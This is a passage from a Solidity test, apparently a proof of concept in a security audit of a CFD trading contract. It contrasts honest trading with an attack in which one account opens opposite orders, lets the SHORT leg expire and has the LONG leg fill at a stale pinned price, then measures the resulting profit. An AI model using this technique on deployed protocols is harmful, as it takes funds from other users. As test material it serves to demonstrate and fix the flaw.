        uint256 w0 = _accountBalances();
        uint256 sizeL = _maxSize(acctL, CfdTypes.Side.LONG);
        uint256 sizeS = _maxSize(acctS, CfdTypes.Side.SHORT);
        notional = (sizeL * PX) / 1e20;
        uint32 wa = mode == Mode.Honest ? 60 : W1;
        uint32 wb = mode == Mode.Honest ? 60 : W2;
        uint64 idS = _commit(acctS, CfdTypes.Side.SHORT, sizeS, MARGIN, false, wa);
        uint64 idL = _commit(acctL, CfdTypes.Side.LONG, sizeL, MARGIN, false, wb);
        uint256 c = _now();
        _advance(1); // commit + 1: pinned update at PX
        if (mode == Mode.Attack) {
            _warpTo(c + W1); // SHORT leg's deadline: the release is down, SHORT declined
            _warpTo(c + W2); // LONG leg's deadline: executed at the stale pin (prunes the lapsed SHORT)
            require(_executed(_ownerExec(acctL, idL, PX)), "LONG fills at the stale pin");
        }
        _warpTo(c + latency);
        if (_isPending(idS)) _keeperExec(idS, PX);
        if (_isPending(idL)) _keeperExec(idL, PX);
        if (mode == Mode.Attack) {
            assertEq(uint256(_reason(idS)), uint256(OrderV3Types.TerminalReason.Expired), "SHORT lapsed");
            assertEq(uint256(_reason(idL)), uint256(OrderV3Types.TerminalReason.Executed), "LONG filled");
        } else {
            assertEq(uint256(_reason(idS)), uint256(OrderV3Types.TerminalReason.Executed), "honest SHORT filled");
            assertEq(uint256(_reason(idL)), uint256(OrderV3Types.TerminalReason.Executed), "honest LONG filled");
        }
        _advance(30);
        _live(p1);
        uint64 cS;
        uint64 cL;
        if (_sizeOf(address(acctS)) != 0) cS = _commit(acctS, CfdTypes.Side.SHORT, _sizeOf(address(acctS)), 0, true, 60);
        if (_sizeOf(address(acctL)) != 0) cL = _commit(acctL, CfdTypes.Side.LONG, _sizeOf(address(acctL)), 0, true, 60);
        _advance(latency);
        if (cS != 0) require(_executed(_keeperExec(cS, p1)), "close S");
        if (cL != 0) require(_executed(_keeperExec(cL, p1)), "close L");
        pnl = int256(_accountBalances()) - int256(w0);
    }
}
